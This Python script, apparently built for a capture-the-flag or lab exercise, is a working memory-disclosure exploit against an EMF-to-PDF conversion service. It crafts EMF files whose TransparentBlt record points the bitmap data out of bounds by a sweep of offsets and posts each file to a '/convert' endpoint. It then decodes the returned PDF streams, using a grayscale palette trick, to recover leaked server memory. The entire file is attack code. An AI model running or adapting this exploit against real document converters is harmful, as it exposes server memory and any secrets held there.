#!/usr/bin/env python3
from __future__ import annotations

import argparse
import json
import re
import struct
import time
import urllib.error
import urllib.request
import uuid
import zlib
from pathlib import Path

EMR_HEADER = 0x01
EMR_EOF = 0x0E
EMR_GDICOMMENT = 0x46
EMR_TRANSPARENTBLT = 0x74


def u32(x: int) -> bytes:
    return struct.pack("<I", x & 0xFFFFFFFF)


def i32(x: int) -> bytes:
    return struct.pack("<i", x)


def f32(x: float) -> bytes:
    return struct.pack("<f", x)


def pad4(b: bytes) -> bytes:
    return b + b"\0" * ((4 - len(b) % 4) % 4)


def record(typ: int, body: bytes, force_size: int | None = None) -> bytes:
    size = 8 + len(body) if force_size is None else force_size
    assert size % 4 == 0 and size >= 8
    if force_size is not None:
        assert len(body) == size - 8
    else:
        body = pad4(body)
        size = 8 + len(body)
    return u32(typ) + u32(size) + body


def header(total_bytes: int, n_records: int) -> bytes:
    body = b"".join([
        struct.pack("<iiii", 0, 0, 1200, 1200),
        struct.pack("<iiii", 0, 0, 120000, 120000),
        u32(0x464D4520),
        u32(0x00010000),
        u32(total_bytes),
        u32(n_records),
        struct.pack("<HH", 16, 0),
        u32(0), u32(0),
        u32(0),
        struct.pack("<ii", 1200, 1200),
        struct.pack("<ii", 100, 100),
    ])
    assert len(body) == 80
    return record(EMR_HEADER, body)


def eof() -> bytes:
    return record(EMR_EOF, u32(0) + u32(16) + u32(20))


def gdi_comment(payload: bytes) -> bytes:
    payload = pad4(payload)
    return record(EMR_GDICOMMENT, u32(len(payload)) + payload)


def bitmapinfo_8bpp(width: int, height: int = 1) -> bytes:
    rowbytes = ((width + 3) // 4) * 4
    bih = struct.pack(
        "<IiiHHIIiiII",
        40,
        width,
        height,
        1,
        8,
        0,
        rowbytes * height,
        2835,
        2835,
        256,
        0,
    )
    palette = b"".join(bytes([i, i, i, 0]) for i in range(256))
    return bih + palette


def transparent_blt(width: int, delta: int) -> bytes:
    rowbytes = ((width + 3) // 4) * 4
    bmi = bitmapinfo_8bpp(width, 1)
    fixed_body_len = 0x64
    fixed_record_len = 0x6C
    off_bmi = fixed_record_len
    cb_bmi = len(bmi)
    off_bits = fixed_record_len + cb_bmi + delta
    suffix = bmi
    body = b"".join([
        struct.pack("<iiii", 0, 0, max(1, width), 1),
        i32(80), i32(140), i32(max(1, width)), i32(1),
        u32(0x00FFFFFF),
        i32(0), i32(0),
        f32(1.0), f32(0.0), f32(0.0), f32(1.0), f32(0.0), f32(0.0),
        u32(0),
        u32(0),
        u32(off_bmi), u32(cb_bmi), u32(off_bits), u32(rowbytes),
        i32(max(1, width)), i32(1),
        suffix,
    ])
    assert len(body) == fixed_body_len + len(suffix)
    return record(EMR_TRANSPARENTBLT, body, force_size=8 + len(body))


def build(width: int, delta: int, tail: bytes) -> bytes:
    marker = b"C08TAIL!" + tail
    recs = [
        transparent_blt(width, delta),
        gdi_comment(marker),
    ]
    total = 88 + sum(map(len, recs)) + 20
    return header(total, 1 + len(recs) + 1) + b"".join(recs) + eof()


def multipart(filename: str, content: bytes) -> tuple[bytes, str]:
    boundary = ("----codex08" + uuid.uuid4().hex).encode()
    body = b"\r\n".join([
        b"--" + boundary,
        f'Content-Disposition: form-data; name="file"; filename="{filename}"'.encode(),
        b"Content-Type: application/octet-stream",
        b"",
        content,
        b"--" + boundary + b"--",
        b"",
    ])
    return body, "multipart/form-data; boundary=" + boundary.decode()


def post(target: str, name: str, content: bytes, timeout: float) -> tuple[int, bytes]:
    url = target.rstrip("/")
    if not url.endswith("/convert"):
        url += "/convert"
    body, ctype = multipart(name, content)
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", ctype)
    req.add_header("Content-Length", str(len(body)))
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def streams(pdf: bytes) -> list[bytes]:
    out: list[bytes] = []
    for m in re.finditer(rb"stream\r?\n", pdf):
        end = pdf.find(b"endstream", m.end())
        if end < 0:
            continue
        raw = pdf[m.end():end].rstrip(b"\r\n")
        out.append(raw)
        for wbits in (zlib.MAX_WBITS, -zlib.MAX_WBITS):
            try:
                out.append(zlib.decompress(raw, wbits))
                break
            except Exception:
                pass
    return out


def collapse_rgb_triplets(blob: bytes, min_len: int = 12) -> list[bytes]:
    hits: list[bytes] = []
    for off in range(3):
        cur = bytearray()
        i = off
        while i + 2 < len(blob):
            if blob[i] == blob[i + 1] == blob[i + 2]:
                cur.append(blob[i])
                i += 3
                continue
            if len(cur) >= min_len:
                hits.append(bytes(cur))
            cur.clear()
            i += 1
        if len(cur) >= min_len:
            hits.append(bytes(cur))
    return hits


def printable(b: bytes) -> str:
    return "".join(chr(x) if 32 <= x < 127 else "." for x in b)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://host.docker.internal:18090")
    ap.add_argument("--out", type=Path, default=Path("solve/attempt-codex-08/work/transparentblt-memory"))
    ap.add_argument("--width", type=int, default=64)
    ap.add_argument("--timeout", type=float, default=25.0)
    ap.add_argument("--deltas", default="-32,-16,0,4,8,12,16,24,32,48,64,96,128,192,256,384,512,768,1024,1536,2048,3072,4096,6144,8192")
    args = ap.parse_args()

    args.out.mkdir(parents=True, exist_ok=True)
    deltas = [int(x, 0) for x in args.deltas.split(",") if x.strip()]
    summary = []
    for delta in deltas:
        name = f"tb_delta_{delta:+05d}.emf".replace("+", "p").replace("-", "m")
        tail = (f"DELTA={delta:08x};".encode() + b"Q" * 96)
        emf = build(args.width, delta, tail)
        (args.out / name).write_bytes(emf)
        item = {"delta": delta, "emf": name, "emf_len": len(emf)}
        try:
            status, body = post(args.target, name, emf, args.timeout)
            item["status"] = status
            item["bytes"] = len(body)
            dst = args.out / (Path(name).stem + (".pdf" if body.startswith(b"%PDF") else ".bin"))
            dst.write_bytes(body)
            if body.startswith(b"%PDF"):
                collapsed: list[str] = []
                raw_hits: list[str] = []
                for s in streams(body):
                    if b"C08TAIL!" in s or b"DELTA=" in s:
                        raw_hits.append("tail_raw")
                    for c in collapse_rgb_triplets(s):
                        if b"C08TAIL!" in c or b"DELTA=" in c or len(set(c[:16])) > 3:
                            collapsed.append(printable(c[:96]))
                item["collapsed"] = collapsed[:8]
                item["raw_hits"] = raw_hits
            else:
                item["preview"] = body[:160].decode("latin1", "replace")
        except Exception as exc:
            item["error"] = repr(exc)
        print(json.dumps(item, sort_keys=True), flush=True)
        summary.append(item)
        if item.get("status", 0) >= 500 or "error" in item:
            time.sleep(0.5)
    (args.out / "summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
